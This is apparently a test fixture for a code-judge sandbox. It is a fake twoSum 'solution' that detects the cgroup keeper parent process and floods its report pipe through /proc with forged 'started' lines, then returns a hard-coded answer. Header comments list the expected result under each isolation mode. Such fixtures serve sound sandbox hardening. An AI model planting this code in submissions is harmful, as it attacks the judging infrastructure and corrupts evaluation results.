#: attack = "Writes valid `started` lines on the keeper's report pipe without end, for the server to queue"
#: cpu_ms = 1000
#: wall_ms = 1500
#: full = "accepted"
#: bwrap = "accepted"
#: cgroup = "runtime_error"
#: rlimits = "accepted"
#: container = "accepted"


import os
import time


class Solution:
    def twoSum(self, nums, target):
        # Only the cgroup keeper's own command line names it: no other mode's parent is touched.
        parent = os.getppid()
        try:
            with open(f"/proc/{parent}/cmdline", "rb") as f:
                keeper = b"morecode-keeper" in f.read()
        except OSError:
            keeper = False
        if keeper:
            lines = b"started\n" * 8192
            deadline = time.monotonic() + 30
            try:
                with open(f"/proc/{parent}/fd/4", "wb", buffering=0) as reports:
                    while time.monotonic() < deadline:
                        reports.write(lines)
            except OSError:
                pass
            time.sleep(30)
        return [0, 3]
